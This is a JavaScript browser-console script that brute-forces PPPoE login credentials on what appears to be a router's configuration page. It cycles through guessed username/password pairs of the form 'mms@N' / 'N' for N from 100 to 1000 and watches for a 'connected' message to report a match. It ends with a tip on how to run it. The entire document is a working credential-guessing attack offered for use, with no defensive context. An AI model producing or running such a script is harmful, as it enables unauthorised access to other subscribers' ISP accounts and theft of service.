async function checkCredentials(start = 100, end = 1000, delayMs = 6000) {
  function findContext() {
    const docs = [document];
    document.querySelectorAll("iframe").forEach((frame) => {
      try {
        if (frame.contentDocument) docs.push(frame.contentDocument);
      } catch (e) {}
    });

    for (const doc of docs) {
      const inputs = Array.from(
        doc.querySelectorAll('input[type="text"], input[type="password"]')
      ).filter((el) => el.offsetParent !== null);

      const userInput =
        inputs.find((el) =>
          (el.name || el.id || el.placeholder || "")
            .toLowerCase()
            .match(/user|usr|pppoe.*name|account/)
        ) || inputs[0];

      const passInput =
        inputs.find(
          (el) =>
            el !== userInput &&
            (el.type === "password" ||
              (el.name || el.id || el.placeholder || "")
                .toLowerCase()
                .match(/pwd|pass|secret/))
        ) || inputs[1];

      const okBtn = Array.from(
        doc.querySelectorAll('button, input[type="button"], input[type="submit"], a')
      ).find((el) =>
        (el.innerText || el.value || "").trim().toLowerCase() === "ok"
      );

      if (userInput && passInput) {
        return { doc, userInput, passInput, okBtn };
      }
    }
    return null;
  }

  for (let i = start; i <= end; i++) {
    const ctx = findContext();
    if (!ctx) {
      console.log("Could not find PPPoE username/password fields. Check that PPPoE is selected.");
      return;
    }

    const { doc, userInput, passInput, okBtn } = ctx;
    const userVal = `mms@${i}`;
    const passVal = `${i}`;

    userInput.focus();
    userInput.value = userVal;
    userInput.dispatchEvent(new Event("input", { bubbles: true }));
    userInput.dispatchEvent(new Event("change", { bubbles: true }));
    userInput.dispatchEvent(new Event("blur", { bubbles: true }));

    passInput.focus();
    passInput.value = passVal;
    passInput.dispatchEvent(new Event("input", { bubbles: true }));
    passInput.dispatchEvent(new Event("change", { bubbles: true }));
    passInput.dispatchEvent(new Event("blur", { bubbles: true }));

    console.log(`Testing [${i}/${end}]: ${userVal} / ${passVal}`);

    if (okBtn) {
      okBtn.click();
    } else {
      console.log("OK button not auto-detected; click OK manually if needed.");
    }

    await new Promise((r) => setTimeout(r, delayMs));

    const pageText = doc.body.innerText || "";
    if (/connected\.?\s*you can access the internet/i.test(pageText)) {
      console.log(`MATCH FOUND -> Username: ${userVal} | Password: ${passVal}`);
      break;
    }
  }

  console.log("Done.");
}

// Tip: Test a smaller range first, e.g. checkCredentials(100, 120, 6000)
checkCredentials(100, 1000, 6000);